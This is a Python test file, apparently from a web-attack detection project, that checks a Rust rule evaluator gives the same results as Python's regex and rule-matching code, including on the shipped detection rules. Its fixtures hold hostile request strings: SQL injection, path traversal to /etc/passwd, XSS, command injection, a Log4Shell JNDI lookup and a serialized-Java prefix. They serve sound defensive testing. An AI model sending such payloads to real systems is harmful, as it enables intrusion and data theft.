"""The exact evaluator and the engine must evaluate rules alike.

``immunity-edge match`` (``edge/src/exact.rs``, Rust) answers what ``rules._eval`` answers, for every
match tree and every view, or says that it has no exact answer ("unportable") and why. This test puts
a fixed set of cases to both, made by the grammars of the fuzzers in ``edge/tools``:

* regular expressions of every construct, on texts chosen for where two engines differ;
* match trees of every operator and shape, on views with values of every JSON type;
* rule sets and the rules the index returns for a view;
* ``str()``, ``float()`` and ``fnmatch`` on their own;
* the rules that ship with the engine, on a few thousand requests.

Where the evaluator answers, the answer must be Python's. Where Python raises, the evaluator must
not answer. Nothing in the shipped rules may be unportable.

It needs the edge to be built (``cd edge && cargo build --release``) and is skipped otherwise. The
evaluator's tables are generated from one Python version (``edge/tools/gen_rule_tables.py``); under
another version of Python, which may read a pattern or classify a character differently, the test is
skipped as well. The fuzzers run the same comparison on millions of cases:

    PYTHONPATH=src python edge/tools/fuzz_regex.py --comparisons 5000000
    PYTHONPATH=src python edge/tools/fuzz_rules.py --part trees --comparisons 2000000
"""

import json
import os
import random
import re
import subprocess
import sys
import unicodedata
import unittest
import warnings
from pathlib import Path

from dynamic_immunity.events import http_event
from dynamic_immunity.innate import load_innate

from test_edge_conformance import requests

ROOT = Path(__file__).resolve().parents[1]
BINARY = ROOT / "edge" / "target" / "release" / ("immunity-edge.exe" if os.name == "nt" else "immunity-edge")
TOOLS = ROOT / "edge" / "tools"
ASCII_TEXTS = ["", "/", "/api/search?q=red+shoes&page=2", "/q?a=1' union all select 1--", "/files?name=../../etc/passwd", "/.env",
               "/page?x=<script>alert(1)</script>", "/ping?host=a;cat /etc/passwd", "sqlmap/1.8", "x\n", "a\nb\n"]


def ask(lines):
    done = subprocess.run([str(BINARY), "match"], input=("\n".join(lines) + "\n").encode("utf-8"), capture_output=True, timeout=300)
    assert done.returncode == 0, done.stderr.decode("utf-8", "replace")[-2000:]
    answers = done.stdout.decode("utf-8").split("\n")[:-1]
    assert len(answers) == len(lines), (len(answers), len(lines))
    return [json.loads(line) for line in answers]


def regexes_of(node, found):
    if isinstance(node, dict):
        if node.get("op") == "regex":
            found.append(node["value"])
        for inner in node.values():
            regexes_of(inner, found)
    elif isinstance(node, list):
        for inner in node:
            regexes_of(inner, found)
    return found


@unittest.skipUnless(BINARY.is_file(), "the edge is not built: cd edge && cargo build --release")
class EvaluatorAnswersAsPythonDoes(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        about = ask([json.dumps({"about": 1})])[0]
        here = f"{sys.version_info.major}.{sys.version_info.minor}"
        if about["python"].rsplit(".", 1)[0] != here or about["unicode"] != unicodedata.unidata_version:
            raise unittest.SkipTest(f"the evaluator answers as Python {about['python']} (Unicode {about['unicode']}) does; "
                                    f"this is Python {here} (Unicode {unicodedata.unidata_version})")
        sys.path.insert(0, str(TOOLS))
        import fuzz_regex
        import fuzz_rules
        cls.fuzz_regex, cls.fuzz_rules = fuzz_regex, fuzz_rules
        fuzz_rules.BINARY, fuzz_rules.ORDERED = BINARY, about["keeps_order"]
        warnings.simplefilter("ignore", FutureWarning)      # "possible nested set" and the like: patterns are made to try them

    def test_the_tables_are_those_of_this_python(self):
        done = subprocess.run([sys.executable, str(TOOLS / "gen_rule_tables.py"), "--check"], capture_output=True, timeout=120)
        self.assertEqual(done.returncode, 0, done.stderr.decode("utf-8", "replace")[-500:])

    def compare_patterns(self, seed, count, texts, focus=None):
        """``count`` patterns of one grammar on ``texts`` texts each. Returns how many answers were compared."""
        rng = random.Random(seed)
        cases, lines = [], []
        for _ in range(count):
            maker = self.fuzz_regex.Maker(rng, focus, long_texts=False)
            pattern = maker.pattern()
            sample = [maker.text() for _ in range(texts)]
            try:
                compiled = re.compile(pattern)
            except Exception as error:
                expected = type(error).__name__
            else:
                expected = [compiled.search(text) is not None for text in sample]
            cases.append((pattern, sample, expected))
            lines.append(json.dumps({"pattern": pattern, "texts": sample, "trace": True, "both": True}))
        compared = found = refused = 0
        for (pattern, sample, expected), answer in zip(cases, ask(lines)):
            if isinstance(expected, str):
                # Python raises: no answer here either, and none that says Python would have one.
                self.assertIn(answer.get("refused"), ("python", "unsure"), (pattern, expected, answer))
                refused += 1
                continue
            self.assertNotEqual(answer.get("refused"), "python", pattern)
            for text, want, got in zip(sample, expected, answer["results"]):
                if isinstance(got, dict):
                    self.assertNotIn("disagree", got["unportable"], (pattern, text))
                    self.assertNotEqual(got["unportable"], "internal error", (pattern, text))
                    continue
                self.assertEqual(got, want, (pattern, text))
                compared += 1
                found += want
        self.assertGreater(found, compared // 8, focus)                 # the patterns are not all misses, nor all hits
        self.assertGreater(compared - found, compared // 8, focus)
        return compared, refused

    def test_regular_expressions(self):
        compared, refused = self.compare_patterns(20261212, 1500, 24)
        self.assertGreater(compared, 15000)
        self.assertGreater(refused, 100)                                # patterns Python refuses are among them

    def test_regular_expressions_of_one_kind(self):
        for focus, least in (("atomic", 2500), ("case", 9000), ("boundary", 9000), ("prefix", 9000)):
            compared, _ = self.compare_patterns(4711, 400, 24, focus)
            self.assertGreater(compared, least, focus)

    def part(self, name, seed, count, each, least):
        function = self.fuzz_rules.PARTS[name][0]
        tally, wrong, _ = function(random.Random(seed), count, each)
        self.assertEqual(wrong, [], name)
        self.assertGreater(tally["answered"] if "answered" in tally else tally["comparisons"], least, name)
        return tally

    def test_match_trees(self):
        tally = self.part("trees", 20261212, 400, 12, 4000)
        self.assertGreater(tally["true"], 500)
        self.assertGreater(tally["false"], 500)
        self.assertGreater(tally["python raises, said so"], 100)        # malformed trees are among them
        self.assertGreater(tally["also Rule.matches"], 400)

    def test_the_index_leaves_no_matching_rule_out(self):
        tally = self.part("index", 20261212, 80, 8, 600)
        self.assertGreater(tally["rules that match"], 500)
        self.assertGreater(tally["same as RuleIndex.candidates"], 300)
        self.assertLess(tally["candidates"], tally["rules"] * 0.7)      # and it does leave rules out

    def test_texts_numbers_and_globs(self):
        self.part("str", 1, 6000, 1, 4000)
        self.part("float", 1, 6000, 1, 5000)
        self.part("glob", 1, 500, 12, 5000)
        self.part("dicts", 1, 300, 6, 1000)

    def test_nothing_in_the_shipped_rules_is_unportable(self):
        innate = load_innate()
        self.assertGreater(len(innate), 25)
        answers = ask([json.dumps({"match": rule.match, "view": {}, "trace": True}) for rule in innate])
        for rule, answer in zip(innate, answers):
            self.assertNotIn("not_portable", answer, rule.id)
            self.assertIs(answer.get("result"), rule.matches({}), rule.id)
        # Every regular expression in them has an exact form, and the fast one for ASCII text.
        patterns = sorted(set(regexes_of([rule.match for rule in innate], [])))
        self.assertGreater(len(patterns), 25)
        answers = ask([json.dumps({"pattern": pattern, "texts": ASCII_TEXTS, "trace": True, "both": True}) for pattern in patterns])
        for pattern, answer in zip(patterns, answers):
            self.assertNotIn("refused", answer, pattern)
            self.assertEqual(answer["tiers"], "f" * len(ASCII_TEXTS), pattern)
            compiled = re.compile(pattern)
            self.assertEqual(answer["results"], [compiled.search(text) is not None for text in ASCII_TEXTS], pattern)

    def test_the_shipped_rules_on_requests(self):
        innate = load_innate()
        sent, kinds = requests(seed=7)
        chosen = [request for request, kind in zip(sent, kinds) if kind in ("ordinary", "attack", "hostile", "agent")][:4500]
        views = [http_event(request["method"], request["target"], dict(map(tuple, request["headers"])), b"", request["ip"]).view
                 for request in chosen]
        # With a body as well: half of the rules look at one.
        bodies = ("a=1&b=2", "q=1' union select 1--", '{"note": "한글 본문"}', "x=${jndi:ldap://x.invalid/a}", "rO0ABXNyABFqYXZh")
        views += [http_event("POST", "/api/items", {"Host": "shop.example", "Content-Type": "application/x-www-form-urlencoded"},
                             body.encode("utf-8"), "203.0.113.9").view for body in bodies]
        answer = ask([json.dumps({"rules": [rule.match for rule in innate], "views": views})])[0]
        matched = 0
        for view, got in zip(views, answer["results"]):
            self.assertEqual(got, [position for position, rule in enumerate(innate) if rule.matches(view)], view.get("target"))
            matched += len(got)
        self.assertGreater(matched, 400)                                # the attacks are found
        self.assertLess(matched, len(views))                            # and ordinary requests are not


if __name__ == "__main__":
    unittest.main()
